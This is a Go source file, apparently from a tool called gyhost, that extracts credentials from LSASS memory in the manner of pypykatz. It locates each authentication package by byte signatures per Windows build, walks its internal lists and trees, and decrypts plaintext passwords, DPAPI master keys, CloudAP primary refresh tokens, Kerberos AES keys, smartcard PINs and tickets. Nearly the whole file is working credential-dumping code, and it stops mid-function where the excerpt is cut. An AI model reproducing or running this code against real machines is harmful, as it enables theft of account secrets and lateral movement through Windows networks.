// Package winhash 的 LSASS 其它认证包凭证提取。
//
// 对齐 pypykatz lsadecryptor/packages：wdigest、ssp、livessp、tspkg、
// kerberos、dpapi、cloudap 与 MSV 会话内的 credman。每个包都先定位模块
// 内的签名，再按模板结构遍历链表/AVL 树，最后用 LSA 密钥解密密码。
package winhash

import (
	"crypto/sha1"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"strings"

	"gyhost/internal/i18n"
)

// WDigestCred 是 wdigest 包的凭证。
type WDigestCred struct {
	Username   string
	DomainName string
	Password   string
	Raw        []byte
	LUID       uint64
}

// SSPCred 是 ssp 包的凭证（字段与 wdigest 相同）。
type SSPCred = WDigestCred

// LiveSSPCred 是 livessp 包的凭证（字段与 wdigest 相同）。
type LiveSSPCred = WDigestCred

// TSPkgCred 是 tspkg 包的凭证（字段与 wdigest 相同）。
type TSPkgCred = WDigestCred

// CredmanCred 是 MSV 会话内的 credman 凭证。
type CredmanCred struct {
	Username   string
	DomainName string
	Password   string
	Raw        []byte
	LUID       uint64
}

// KerberosTicket 是一条缓存的 Kerberos 票据元数据。
type KerberosTicket struct {
	Type            int // 0=TGT 1=TGS 2=CLIENT
	ServiceName     []string
	ServiceNameType int16
	DomainName      string
	ETargetName     []string
	ETargetNameType int16
	TargetDomain    string
	EClientName     []string
	EClientNameType int16
	AltTargetDomain string
	Description     string
	StartTime       uint64
	EndTime         uint64
	RenewUntil      uint64
	KeyType         uint32
	Key             []byte
	SessionKey      []byte
	TicketFlags     uint32
	TicketEncType   uint32
	TicketKvno      uint32
	Ticket          []byte
}

// KerberosCred 是 kerberos 包的凭证。
type KerberosCred struct {
	Username   string
	DomainName string
	Password   string
	Raw        []byte
	LUID       uint64
	PIN        string
	PINRaw     []byte
	CardInfo   map[string]string
	AES128     []byte
	AES256     []byte
	Tickets    []KerberosTicket
}

// DPAPICred 是 dpapi 包的凭证。
type DPAPICred struct {
	LUID          uint64
	KeyGUID       string
	MasterKey     string
	SHA1MasterKey string
}

// CloudapCred 是 cloudap 包的凭证。
type CloudapCred struct {
	LUID         uint64
	Cachedir     string
	PRT          string
	KeyGUID      string
	DPAPIKey     string
	DPAPIKeySHA1 string
}

// ---- 通用 ----

// findFirstEntry 定位模块内签名的首个链表入口。
//
// 返回 (入口值, 入口指针所在位置)，对齐各包 find_first_entry 流程。
func findFirstEntry(r *lsassReader, module string, sig []byte, firstEntryOffset int) (uint64, uint64, error) {
	pos, err := r.md.SearchInModule(module, sig)
	if err != nil || pos < 0 {
		return 0, 0, fmt.Errorf("%s: %s", module, i18n.T("winhash.err.lsa_sig"))
	}
	ptrLoc, ok := r.getPtrWithOffset(pos + int64(firstEntryOffset))
	if !ok {
		return 0, 0, errors.New(i18n.T("winhash.err.lsa_key"))
	}
	ptr, ok := r.getPtr(ptrLoc)
	if !ok {
		return 0, 0, errors.New(i18n.T("winhash.err.lsa_key"))
	}
	return ptr, ptrLoc, nil
}

// listHeadNext 遍历以 head 为链表头、start 为首项的链表。
//
// 对齐 walk_list 语义：head（指针位置）视为已见，避免把链表头当实体解析。
func listHeadWalk(r *lsassReader, head, start uint64, fn func(addr uint64) error) {
	next := func(addr uint64) (uint64, bool) { return r.readPtr(addr) }
	walkList(r, head, start, 255, next, fn)
}

// ---- credman（MSV 会话内） ----

// parseCredman 解析 MSV 会话的 CredentialManager 链表。
//
// 对齐 parse_credman_credentials：SET_LIST_ENTRY → LIST_STARTER →
// KIWI_CREDMAN_LIST_ENTRY（结构从 Flink 前 56 字节开始，向后读取）。
func parseCredman(r *lsassReader, keys *lsaKeys, credManagerPtr uint64, sessionLUID uint64) []CredmanCred {
	if credManagerPtr == 0 {
		return nil
	}
	// KIWI_CREDMAN_SET_LIST_ENTRY: Flink(8) Blink(8) unk0(4) align(4) list1(8) list2(8)。
	r.move(credManagerPtr)
	r.readUint() // Flink
	r.readUint() // Blink
	r.readUint32()
	r.align(0)
	list1, ok := r.readUint()
	if !ok || list1 == 0 {
		return nil
	}
	// KIWI_CREDMAN_LIST_STARTER: unk0(4) align(4) start(8)。
	r.move(list1)
	r.readUint32()
	r.align(0)
	start, ok := r.readUint()
	if !ok {
		return nil
	}
	startLoc := r.tell() - 8
	if start == startLoc {
		return nil // 空链表
	}

	var creds []CredmanCred
	listHeadWalk(r, startLoc, start, func(addr uint64) error {
		// KIWI_CREDMAN_LIST_ENTRY 从 Flink 前 56 字节开始（对齐参考实现）。
		r.move(addr - 56)
		r.align(0)
		cbEnc, ok := r.readUint32()
		if !ok {
			return errors.New("credman entry")
		}
		r.align(0)
		encPtr, ok := r.readUint()
		if !ok {
			return errors.New("credman entry")
		}
		r.readUint32()
		r.readUint32()
		r.readUint() // unk2
		r.readUint() // unk3
		r.readUint() // UserName（PWSTR，未使用）
		r.readUint32()
		r.align(0)
		flink, ok := r.readUint()
		if !ok {
			return errors.New("credman entry")
		}
		r.readUint()          // Blink
		r.readUint()          // unk4.Flink
		r.readUint()          // unk4.Blink
		r.readUnicodeString() // type
		r.readUint()          // unk5
		r.readUnicodeString() // server1
		r.readUint()
		r.readUint()
		r.readUint()
		r.readUint()
		r.readUint()
		user, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		r.readUint32() // unk11
		r.align(0)
		server2, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		cc := CredmanCred{LUID: sessionLUID}
		cc.Username = readStringOrEmpty(r, user)
		cc.DomainName = readStringOrEmpty(r, server2)
		if cbEnc != 0 && encPtr != 0 {
			if enc, ok := r.readAt(encPtr, int(cbEnc)); ok {
				if strings.HasSuffix(cc.Username, "$") {
					cc.Password, cc.Raw = keys.decryptPassword(r, enc, true, 0)
				} else {
					cc.Password, cc.Raw = keys.decryptPassword(r, enc, false, 0)
				}
			}
		}
		creds = append(creds, cc)
		_ = flink
		return nil
	})
	return creds
}

// ---- wdigest ----

// parseWDIGEST 提取 wdigest 包凭证。
func parseWDIGEST(r *lsassReader, keys *lsaKeys, build uint32) ([]WDigestCred, error) {
	var sig []byte
	primaryOffset := 48
	switch {
	case build >= 2600 && build < 3790:
		sig = []byte{0x48, 0x3b, 0xda, 0x74}
		primaryOffset = 36
	case build >= 3790 && build < 6000:
		sig = []byte{0x48, 0x3b, 0xda, 0x74}
	case build >= 6000 && build < 22000:
		sig = []byte{0x48, 0x3b, 0xd9, 0x74}
	default:
		sig = []byte{0x48, 0x3b, 0xc6, 0x74, 0x11, 0x8b, 0x4b, 0x20, 0x39, 0x48}
	}
	ptrEntry, ptrLoc, err := findFirstEntry(r, "wdigest.dll", sig, -4)
	if err != nil {
		return nil, err
	}
	var creds []WDigestCred
	listHeadWalk(r, ptrLoc, ptrEntry, func(addr uint64) error {
		// WdigestListEntry: Flink(8) Blink(8) usage(4) align(4) this_entry(8) luid(8)
		r.move(addr)
		_, ok := r.readUint()
		if !ok {
			return errors.New("wdigest entry")
		}
		r.readUint() // Blink
		r.readUint32()
		r.align(0)
		thisEntry, ok := r.readUint()
		if !ok {
			return errors.New("wdigest entry")
		}
		luid, ok := r.readUint()
		if !ok {
			return errors.New("wdigest entry")
		}
		if thisEntry == 0 {
			return nil
		}
		// 在 this_entry + primary_offset 处读三个 LSA_UNICODE_STRING。
		r.move(thisEntry + uint64(primaryOffset))
		user, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		domain, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		password, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		username, _ := r.readString(user)
		domainname, _ := r.readString(domain)
		enc, _ := r.readMaxData(password)
		wc := WDigestCred{Username: username, DomainName: domainname, LUID: luid}
		if strings.HasSuffix(username, "$") {
			wc.Password, wc.Raw = keys.decryptPassword(r, enc, true, 0)
		} else {
			wc.Password, wc.Raw = keys.decryptPassword(r, enc, false, 0)
		}
		if username == "" && domainname == "" && wc.Password == "" {
			return nil
		}
		creds = append(creds, wc)
		return nil
	})
	return creds, nil
}

// ---- ssp ----

// parseSSP 提取 ssp 包凭证（签名位于 msv1_0.dll）。
func parseSSP(r *lsassReader, keys *lsaKeys, build uint32) ([]SSPCred, error) {
	var sig []byte
	offset := 0
	switch {
	case build < 6000:
		sig = []byte{0xc7, 0x43, 0x24, 0x43, 0x72, 0x64, 0x41, 0xff, 0x15}
		offset = 16
	case build >= 6000 && build < 10240:
		sig = []byte{0xc7, 0x47, 0x24, 0x43, 0x72, 0x64, 0x41, 0x48, 0x89, 0x47, 0x78, 0xff, 0x15}
		offset = 20
	case build >= 10240 && build < 20348:
		sig = []byte{0x24, 0x43, 0x72, 0x64, 0x41, 0xff, 0x15}
		offset = 14
	default:
		sig = []byte{0x24, 0x43, 0x72, 0x64, 0x41, 0x48, 0xff, 0x15}
		offset = 20
	}
	ptrEntry, ptrLoc, err := findFirstEntry(r, "msv1_0.dll", sig, offset)
	if err != nil {
		return nil, err
	}
	var creds []SSPCred
	listHeadWalk(r, ptrLoc, ptrEntry, func(addr uint64) error {
		// KIWI_SSP_CREDENTIAL_LIST_ENTRY X64。
		r.move(addr)
		_, ok := r.readUint()
		if !ok {
			return errors.New("ssp entry")
		}
		r.readUint()   // Blink
		r.readUint32() // References
		r.readUint32() // CredentialReferences
		luid, ok := r.readLUID()
		if !ok {
			return errors.New("ssp entry")
		}
		r.readUint32() // unk0
		r.readUint32() // unk1
		r.readUint32() // unk2
		r.align(0)
		user, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		domain, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		password, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		// 注意：ssp 包中 username/domainname 互换（对齐参考实现）。
		domainname, _ := r.readString(user)
		username, _ := r.readString(domain)
		sc := SSPCred{Username: username, DomainName: domainname, LUID: luid}
		if password.length != 0 {
			enc, _ := r.readMaxData(password)
			if strings.HasSuffix(username, "$") || strings.HasSuffix(domainname, "$") {
				sc.Password, sc.Raw = keys.decryptPassword(r, enc, true, 8)
			} else {
				sc.Password, sc.Raw = keys.decryptPassword(r, enc, false, 8)
			}
		}
		if username == "" && domainname == "" && sc.Password == "" {
			return nil
		}
		creds = append(creds, sc)
		return nil
	})
	return creds, nil
}

// ---- livessp ----

// parseLiveSSP 提取 livessp 包凭证（签名位于 msv1_0.dll）。
func parseLiveSSP(r *lsassReader, keys *lsaKeys) ([]LiveSSPCred, error) {
	sig := []byte{0x74, 0x25, 0x8b}
	ptrEntry, ptrLoc, err := findFirstEntry(r, "msv1_0.dll", sig, -7)
	if err != nil {
		return nil, err
	}
	var creds []LiveSSPCred
	listHeadWalk(r, ptrLoc, ptrEntry, func(addr uint64) error {
		// KIWI_LIVESSP_LIST_ENTRY X64。
		r.move(addr)
		_, ok := r.readUint()
		if !ok {
			return errors.New("livessp entry")
		}
		r.readUint() // Blink
		r.readUint() // unk0
		r.readUint() // unk1
		r.readUint() // unk2
		r.readUint() // unk3
		r.readUint32()
		r.readUint32()
		r.readUint() // unk6
		luid, ok := r.readLUID()
		if !ok {
			return errors.New("livessp entry")
		}
		r.readUnicodeString() // UserName（未使用）
		r.readUint()          // unk7
		suppCredsPtr, ok := r.readUint()
		if !ok {
			return nil
		}
		if suppCredsPtr == 0 {
			return nil
		}
		// KIWI_LIVESSP_PRIMARY_CREDENTIAL: isSupp(4) unk0(4) credentials
		r.move(suppCredsPtr)
		r.readUint32()
		r.readUint32()
		user, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		domain, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		password, ok := r.readUnicodeString()
		if !ok {
			return nil
		}
		username, _ := r.readString(user)
		domainname, _ := r.readString(domain)
		lc := LiveSSPCred{Username: username, DomainName: domainname, LUID: luid}
		if password.length != 0 {
			enc, _ := r.readMaxData(password)
			if strings.HasSuffix(username, "$") {
				lc.Password, lc.Raw = keys.decryptPassword(r, enc, true, 0)
			} else {
				lc.Password, lc.Raw = keys.decryptPassword(r, enc, false, 0)
			}
		}
		creds = append(creds, lc)
		return nil
	})
	return creds, nil
}

// ---- tspkg ----

// parseTSPkg 提取 tspkg 包凭证（AVL 树，签名位于 TSpkg.dll）。
func parseTSPkg(r *lsassReader, keys *lsaKeys, build uint32) ([]TSPkgCred, error) {
	sig := []byte{0x48, 0x83, 0xec, 0x20, 0x48, 0x8d, 0x0d}
	ptrEntry, _, err := findFirstEntry(r, "TSpkg.dll", sig, 7)
	if err != nil {
		return nil, err
	}
	// 参考实现：read RTL_AVL_TABLE at entry_ptr_value，walk BalancedRoot.RightChild。
	r.move(ptrEntry)
	r.readUint() // BalancedRoot.Parent
	r.readUint() // BalancedRoot.LeftChild
	right, _ := r.readUint()
	var nodes []uint64
	walkAVL(r, right, &nodes, maxAVLDepth)
	var creds []TSPkgCred
	for _, ptr := range nodes {
		r.move(ptr)
		// KIWI_TS_CREDENTIAL：x64 <1607 读 108 字节，>=1607 读 112 字节。
		unkLen := 112
		if build < 14393 {
			unkLen = 108
		}
		if _, ok := r.readBytes(unkLen); !ok {
			continue
		}
		luid, ok := r.readLUID()
		if !ok {
			continue
		}
		r.align(0)
		r.readUint() // unk1
		r.readUint() // unk2
		pTsPrimary, ok := r.readUint()
		if !ok || pTsPrimary == 0 {
			continue
		}
		// KIWI_TS_PRIMARY_CREDENTIAL: unk0(8) credentials。
		r.move(pTsPrimary)
		r.readUint()
		user, ok := r.readUnicodeString()
		if !ok {
			continue
		}
		domain, ok := r.readUnicodeString()
		if !ok {
			continue
		}
		password, ok := r.readUnicodeString()
		if !ok {
			continue
		}
		// tspkg 中 username/domainname 互换（对齐参考实现）。
		domainname, _ := r.readString(user)
		username, _ := r.readString(domain)
		tc := TSPkgCred{Username: username, DomainName: domainname, LUID: luid}
		if password.length != 0 {
			enc, _ := r.readMaxData(password)
			if strings.HasSuffix(username, "$") {
				tc.Password, tc.Raw = keys.decryptPassword(r, enc, true, 0)
			} else {
				tc.Password, tc.Raw = keys.decryptPassword(r, enc, false, 0)
			}
		}
		creds = append(creds, tc)
	}
	return creds, nil
}

// ---- dpapi ----

// parseDPAPI 提取 dpapi 包凭证（尝试 lsasrv.dll 与 dpapisrv.dll）。
func parseDPAPI(r *lsassReader, keys *lsaKeys, build uint32) ([]DPAPICred, error) {
	var sig []byte
	offset := 0
	switch {
	case build >= 10240 && build < 14393:
		sig = []byte{0x48, 0x89, 0x4e, 0x08, 0x48, 0x39, 0x48, 0x08}
		offset = -7
	default:
		sig = []byte{0x48, 0x89, 0x4f, 0x08, 0x48, 0x89, 0x78, 0x08}
		offset = 11
	}
	var creds []DPAPICred
	for _, mod := range []string{"lsasrv.dll", "dpapisrv.dll"} {
		ptrEntry, ptrLoc, err := findFirstEntry(r, mod, sig, offset)
		if err != nil {
			continue
		}
		listHeadWalk(r, ptrLoc, ptrEntry, func(addr uint64) error {
			// KIWI_MASTERKEY_CACHE_ENTRY。
			r.move(addr)
			_, ok := r.readUint()
			if !ok {
				return errors.New("dpapi entry")
			}
			r.readUint() // Blink
			luid, ok := r.readLUID()
			if !ok {
				return errors.New("dpapi entry")
			}
			guid, ok := r.read(16)
			if !ok {
				return errors.New("dpapi entry")
			}
			r.readFiletime() // insertTime
			keySize, ok := r.readUint32()
			if !ok {
				return errors.New("dpapi entry")
			}
			if keySize <= 0 || keySize >= 512 {
				return nil
			}
			key, ok := r.readBytes(int(keySize))
			if !ok {
				return nil
			}
			raw, _ := keys.decryptPassword(r, key, true, 0)
			mk, err := hex.DecodeString(raw)
			if err != nil || len(mk) == 0 {
				return nil
			}
			sum := sha1.Sum(mk)
			creds = append(creds, DPAPICred{
				LUID:          luid,
				KeyGUID:       formatGUID(guid),
				MasterKey:     raw,
				SHA1MasterKey: hex.EncodeToString(sum[:]),
			})
			return nil
		})
	}
	return creds, nil
}

// ---- cloudap ----

// parseCloudAP 提取 cloudap 包凭证（签名位于 cloudAP.dll）。
func parseCloudAP(r *lsassReader, keys *lsaKeys, build uint32) ([]CloudapCred, error) {
	if build <= 18362 {
		return nil, nil
	}
	sig := []byte{0x44, 0x8b, 0x01, 0x44, 0x39, 0x42}
	ptrEntry, ptrLoc, err := findFirstEntry(r, "cloudAP.dll", sig, -9)
	if err != nil {
		return nil, err
	}
	var creds []CloudapCred
	listHeadWalk(r, ptrLoc, ptrEntry, func(addr uint64) error {
		// KIWI_CLOUDAP_LOGON_LIST_ENTRY_21H2（build > 1903）。
		r.move(addr)
		_, ok := r.readUint()
		if !ok {
			return errors.New("cloudap entry")
		}
		r.readUint() // Blink
		r.readUint32()
		r.readUint32()
		r.readUint32()
		luid, ok := r.readLUID()
		if !ok {
			return errors.New("cloudap entry")
		}
		r.readUint32() // unk3
		r.align(0)
		r.readUint() // unk4
		r.readUint() // unk5
		cachePtr, ok := r.readUint()
		if !ok {
			return nil
		}
		if cachePtr == 0 {
			return nil
		}
		cc := CloudapCred{LUID: luid}
		// KIWI_CLOUDAP_CACHE_LIST_ENTRY。
		r.move(cachePtr)
		_, ok = r.readUint()
		if !ok {
			return nil
		}
		r.readUint() // Blink
		r.readUint32()
		r.align(0)
		r.readUint() // LockList
		r.readUint() // unk1
		r.readUint() // unk2
		r.readUint() // unk3
		r.readUint() // unk4
		r.readUint() // unk5
		r.readUint32()
		r.readUint32()
		r.readUint32()
		r.readUint32()
		r.readUint() // unkLogin0
		r.readUint() // unkLogin1
		toname, ok := r.readBytes(130)
		if !ok {
			return nil
		}
		r.align(0)
		sidPtr, ok := r.readUint()
		if !ok {
			return nil
		}
		if s, ok := r.readSIDAt(sidPtr); ok {
			cc.Cachedir = s
		}
		// 注意：参考实现 cachedir 来自 toname（UTF-16LE）。
		if name := decodeUTF16LEString(toname); strings.TrimRight(name, "\x00") != "" {
			cc.Cachedir = strings.TrimRight(name, "\x00")
		}
		r.readUint32()
		r.readUint32()
		r.readUint32()
		r.readUint32()
		toDetermine, ok := r.readUint()
		if !ok {
			return nil
		}
		r.readUint() // unk14
		cbPRT, ok := r.readUint32()
		if !ok {
			return nil
		}
		r.align(0)
		prtPtr, ok := r.readUint()
		if !ok {
			return nil
		}
		if cbPRT != 0 && prtPtr != 0 {
			if enc, ok := r.readAt(prtPtr, int(cbPRT)); ok {
				if dec, _ := keys.decryptPassword(r, enc, true, 8); dec != "" {
					cc.PRT = dec
				}
			}
		}
		if toDetermine != 0 {
			// KIWI_CLOUDAP_CACHE_UNK。
			r.move(toDetermine)
			r.readUint32()
			r.readUint32()
			r.readUint32()
			r.readUint32()
			guid, ok := r.read(16)
			if ok {
				cc.KeyGUID = formatGUID(guid)
			}
			unk, ok := r.readBytes(64)
			if ok && len(unk) > 0 {
				if dec, _ := keys.decryptPassword(r, unk, true, 0); dec != "" {
					cc.DPAPIKey = dec
					mk, err := hex.DecodeString(dec)
					if err == nil && len(mk) > 0 {
						sum := sha1.Sum(mk)
						cc.DPAPIKeySHA1 = hex.EncodeToString(sum[:])
					}
				}
			}
		}
		if cc.PRT == "" && cc.KeyGUID == "" {
			return nil
		}
		creds = append(creds, cc)
		return nil
	})
	return creds, nil
}

// ---- kerberos ----

// readKerberosExternalName 读取 KERB_EXTERNAL_NAME（指针 → 结构 → 名称列表）。
func readKerberosExternalName(r *lsassReader, ptr uint64) ([]string, int16, bool) {
	if ptr == 0 {
		return nil, 0, false
	}
	r.move(ptr)
	data, ok := r.read(4)
	if !ok {
		return nil, 0, false
	}
	nameType := int16(binary.LittleEndian.Uint16(data[:2]))
	count := int(binary.LittleEndian.Uint16(data[2:4]))
	r.align(0)
	var names []string
	for i := 0; i < count; i++ {
		us, ok := r.readUnicodeString()
		if !ok {
			break
		}
		if s, ok := r.readString(us); ok {
			names = append(names, s)
		}
	}
	return names, nameType, true
}

// readKerberosBuffer 读取 KIWI_KERBEROS_BUFFER（Length + align + Value ptr）。
func readKerberosBuffer(r *lsassReader) (uint32, uint64, bool) {
	length, ok := r.readUint32()
	if !ok {
		return 0, 0, false
	}
	r.align(0)
	value, ok := r.readUint()
	if !ok {
		return 0, 0, false
	}
	return length, value, true
}

// kerberosSessionKey 解析会话密钥（对齐 KerberosSessionKey.parse）。
func kerberosSessionKey(keyData []byte, keyLen uint32, build uint32) []byte {
	const lsaISOBlobSize = 100
	if build < 10240 || keyLen < lsaISOBlobSize {
		return keyData
	}
	// LSAISO_DATA_BLOB / ENC_LSAISO_DATA_BLOB 之后剩余即 Data。
	if int(keyLen) <= lsaISOBlobSize+10+32 {
		// LSAISO_DATA_BLOB: 7×DWORD + 3×16 + 16 + 2×DWORD = 100。
		if len(keyData) >= lsaISOBlobSize {
			return keyData[lsaISOBlobSize:]
		}
		return nil
	}
	if len(keyData) >= 32 {
		return keyData[32:]
	}
	return nil
}

// parseKerberosTicket 解析一条票据（对齐 KerberosTicket.parse，不含 ASN.1 导出）。
func parseKerberosTicket(r *lsassReader, addr uint64, ttype int, build uint32) *KerberosTicket {
	r.move(addr)
	_, ok := r.readUint()
	if !ok {
		return nil
	}
	r.readUint() // Blink
	r.readUint() // unk0
	r.readUint() // unk1
	servicePtr, ok := r.readUint()
	if !ok {
		return nil
	}
	targetPtr, ok := r.readUint()
	if !ok {
		return nil
	}
	domain, ok := r.readUnicodeString()
	if !ok {
		return nil
	}
	targetDomain, ok := r.readUnicodeString()
	if !ok {
		return nil
	}
	description, ok := r.readUnicodeString()
	if !ok {
		return nil
	}
	altTarget, ok := r.readUnicodeString()
	if !ok {
		return nil
	}
	r.readUnicodeString() // KDCServer
	r.readUnicodeString() // unk10586_d
	clientPtr, ok := r.readUint()
	if !ok {
		return nil
	}
	r.readUint() // name0
	ticketFlags, ok := r.read(4)
	if !ok {
		return nil
	}
	r.readUint32() // unk2
	r.readUint()   // unk14393_0
	keyType, ok := r.readUint32()
	if !ok {
		return nil
	}
	r.align(0)
	keyLen, keyPtr, ok := readKerberosBuffer(r)
	if !ok {
		return nil
	}
	r.readUint() // unk14393_1
	r.readUint() // unk3
	r.readUint() // unk4
	r.readUint() // unk5
	startTime, _ := r.readFiletime()
	endTime, _ := r.readFiletime()
	renewUntil, _ := r.readFiletime()
	r.readUint32() // unk6
	r.readUint32() // unk7
	r.readUint()   // domain(PCWSTR)
	r.readUint32() // unk8
	r.align(0)
	r.readUint() // strangeNames
	r.readUint32()
	encType, ok := r.readUint32()
	if !ok {
		return nil
	}
	kvno, ok := r.readUint32()
	if !ok {
		return nil
	}
	r.align(0)
	ticketLen, ticketPtr, ok := readKerberosBuffer(r)
	if !ok {
		return nil
	}

	kt := &KerberosTicket{
		Type:            ttype,
		DomainName:      readStringOrEmpty(r, domain),
		TargetDomain:    readStringOrEmpty(r, targetDomain),
		Description:     readStringOrEmpty(r, description),
		AltTargetDomain: readStringOrEmpty(r, altTarget),
		StartTime:       startTime,
		EndTime:         endTime,
		RenewUntil:      renewUntil,
		KeyType:         keyType,
		TicketFlags:     binary.BigEndian.Uint32(ticketFlags),
		TicketEncType:   encType,
		TicketKvno:      kvno,
	}
	if svc, t, ok := readKerberosExternalName(r, servicePtr); ok {
		kt.ServiceName = svc
		kt.ServiceNameType = t
	}
	if tgt, t, ok := readKerberosExternalName(r, targetPtr); ok {
		kt.ETargetName = tgt
		kt.ETargetNameType = t
	}
	if cli, t, ok := readKerberosExternalName(r, clientPtr); ok {
		kt.EClientName = cli
		kt.EClientNameType = t
	}
	if keyLen > 0 && keyPtr != 0 {
		if key, ok := r.readAt(keyPtr, int(keyLen)); ok {
			kt.Key = key
			kt.SessionKey = kerberosSessionKey(key, keyLen, build)
		}
	}
	if ticketLen > 0 && ticketPtr != 0 {
		if tk, ok := r.readAt(ticketPtr, int(ticketLen)); ok {
			kt.Ticket = tk
		}
	}
	return kt
}

// readStringOrEmpty 读取 unicode 字符串，失败返回空串。
func readStringOrEmpty(r *lsassReader, us *unicodeString) string {
	s, _ := r.readString(us)
	return s
}

// parseKerberos 提取 kerberos 包凭证（AVL 树，签名位于 kerberos.dll）。
func parseKerberos(r *lsassReader, keys *lsaKeys, build uint32) ([]KerberosCred, error) {
	sig := []byte{0x48, 0x8b, 0x18, 0x48, 0x8d, 0x0d}
	ptrEntry, _, err := findFirstEntry(r, "kerberos.dll", sig, 6)
	if err != nil {
		return nil, err
	}
	// 读取 AVL 表并遍历 BalancedRoot.RightChild。
	r.move(ptrEntry)
	right, ok := r.readUint() // Parent
	if !ok {
		return nil, errors.New(i18n.T("winhash.err.lsa_key"))
	}
	r.readUint() // LeftChild
	right, _ = r.readUint()
	var nodes []uint64
	walkAVL(r, right, &nodes, maxAVLDepth)

	var creds []KerberosCred
	for _, ptr := range nodes {
		r.move(ptr)
		// KIWI_KERBEROS_LOGON_SESSION_10_1607（1607..2022）或其前版本。
		ls := parseKerberosSession(r, build)
		if ls == nil {
			continue
		}
		// 过滤无效节点：LUID 为 0 或超出合理范围（>2^32）的节点是
		// AVL 树遍历到的垃圾指针。真实 Windows LUID 是 32 位值
		// （AuthID 的 high 32 位通常为 0，如 996/997/1acbd 等）。
		// 注意：真实会话（如 LOCAL SERVICE）可能字段全空，不能按
		// 字段空过滤，否则会误删合法会话。
		if ls.LUID == 0 || ls.LUID > 0xFFFFFFFF {
			continue
		}
		cred := KerberosCred{LUID: ls.LUID}
		cred.Username = readStringOrEmpty(r, ls.UserName)
		cred.DomainName = readStringOrEmpty(r, ls.Domaine)
		// pKeyList → 密钥列表（AES128/AES256）。
		if ls.pKeyList != 0 {
			parseKerberosKeys(r, keys, ls.pKeyList, &cred)
		}
		// Password。
		if ls.Password.length != 0 {
			enc, _ := r.readMaxData(ls.Password)
			if strings.HasSuffix(cred.Username, "$") {
				cred.Password, cred.Raw = keys.decryptPassword(r, enc, true, 0)
			} else {
				cred.Password, cred.Raw = keys.decryptPassword(r, enc, false, 0)
			}
		}
		// SmartcardInfos → PIN / cardinfo。
		if ls.SmartcardInfos != 0 {
			parseKerberosCard(r, keys, ls.SmartcardInfos, &cred)
		}
		// Tickets。
		cred.Tickets = parseKerberosTickets(r, build, ls)
		creds = append(creds, cred)
	}
	return creds, nil
}

// kerberosSession 是解析后的 kerberos 会话字段。
type kerberosSession struct {
	LUID           uint64
	UserName       *unicodeString
	Domaine        *unicodeString
	Password       *unicodeString
	pKeyList       uint64
	SmartcardInfos uint64
	tickets1Flink  uint64
	tickets1Loc    uint64
	tickets2Flink  uint64
	tickets2Loc    uint64
	tickets3Flink  uint64
	tickets3Loc    uint64
}

// parseKerberosSession 读取 KIWI_KERBEROS_LOGON_SESSION（x64，1607..24H2 布局相同）。
func parseKerberosSession(r *lsassReader, build uint32) *kerberosSession {
	ks := &kerberosSession{}
	_, ok := r.readUint32() // UsageCount
	if !ok {
		return nil
	}
	r.align(0)
	r.readUint() // unk0.Flink
	r.readUint() // unk0.Blink
	r.readUint() // unk1
	r.readUint32()
	r.align(0)
	r.readFiletime() // unk2
	r.readUint()     // unk4
	r.readUint()     // unk5
	r.readUint()     // unk6
	ks.LUID, ok = r.readLUID()
	if !ok {
		return nil
	}
	r.readFiletime() // unk7
	r.readUint()     // unk8
	r.readUint32()
	r.align(0)
	r.readFiletime() // unk9
	r.readUint()     // unk11
	r.readUint()     // unk12
	r.readUint()     // unk13
	r.align(8)
	// KIWI_KERBEROS_10_PRIMARY_CREDENTIAL_1607。
	var u *unicodeString
	u, ok = r.readUnicodeString()
	if !ok {
		return nil
	}
	ks.UserName = u
	ks.Domaine, ok = r.readUnicodeString()
	if !ok {
		return nil
	}
	r.readUint() // unkFunction
	r.readUint32()
	r.align(0)
	ks.Password, ok = r.readUnicodeString()
	if !ok {
		return nil
	}
	r.readUint32() // IsoPassword.StructSize
	r.align(0)
	r.readUint()   // IsoPassword.isoBlob
	r.readUint32() // unk14
	r.readUint32() // unk15
	r.readUint32() // unk16
	r.readUint32() // unk17
	r.readUint()   // unk18
	r.readUint()   // unk19
	r.readUint()   // unk20
	r.readUint()   // unk21
	r.readUint()   // unk22
	r.readUint()   // unk23
	r.align(0)
	ks.pKeyList, ok = r.readUint()
	if !ok {
		return nil
	}
	r.readUint() // unk26
	// Tickets_1。
	ks.tickets1Flink, _ = r.readUint()
	ks.tickets1Loc = r.tell() - 8
	r.readUint() // Blink
	r.readFiletime()
	// Tickets_2。
	ks.tickets2Flink, _ = r.readUint()
	ks.tickets2Loc = r.tell() - 8
	r.readUint()
	r.readFiletime()
	// Tickets_3。
	ks.tickets3Flink, _ = r.readUint()
	ks.tickets3Loc = r.tell() - 8
	r.readUint()
	r.readFiletime()
	ks.SmartcardInfos, _ = r.readUint()
	return ks
}

// parseKerberosKeys 解析 pKeyList 指向的密钥列表。
func parseKerberosKeys(r *lsassReader, keys *lsaKeys, pKeyList uint64, cred *KerberosCred) {
	// KIWI_KERBEROS_KEYS_LIST_6。
	r.move(pKeyList)
	r.readUint32() // unk0
	cbItem, ok := r.readUint32()
	if !ok || cbItem == 0 || cbItem > 64 {
		return
	}
	r.readUint()
	r.readUint()
	r.readUint()
	r.readUint()
	// 逐个 KERB_HASHPASSWORD_6_1607。
	for i := uint32(0); i < cbItem; i++ {
		// salt(LSA_UNICODE_STRING) stringToKey(ptr) unk0(ptr) generic。
		if _, ok := r.readUnicodeString(); !ok {
			return
		}
		r.readUint() // stringToKey
		r.readUint() // unk0
		// KERB_HASHPASSWORD_GENERIC: Type(4) align Size(8) Checksump(ptr)。
		if _, ok := r.readUint32(); !ok {
			return
		}
		r.align(0)
		size, ok := r.readUint()
		if !ok {
			return
		}
		checksumPtr, ok := r.readUint()
		if !ok {
			return
		}
		if size <= 0 || checksumPtr == 0 {
			continue
		}
		keydata, ok := r.readAt(checksumPtr, int(size))
		if !ok {
			continue
		}
		raw, _ := keys.decryptPassword(r, keydata, true, 0)
		if raw == "" {
			continue
		}
		keyBytes, err := hex.DecodeString(raw)
		if err != nil {
			continue
		}
		switch {
		case size <= 24:
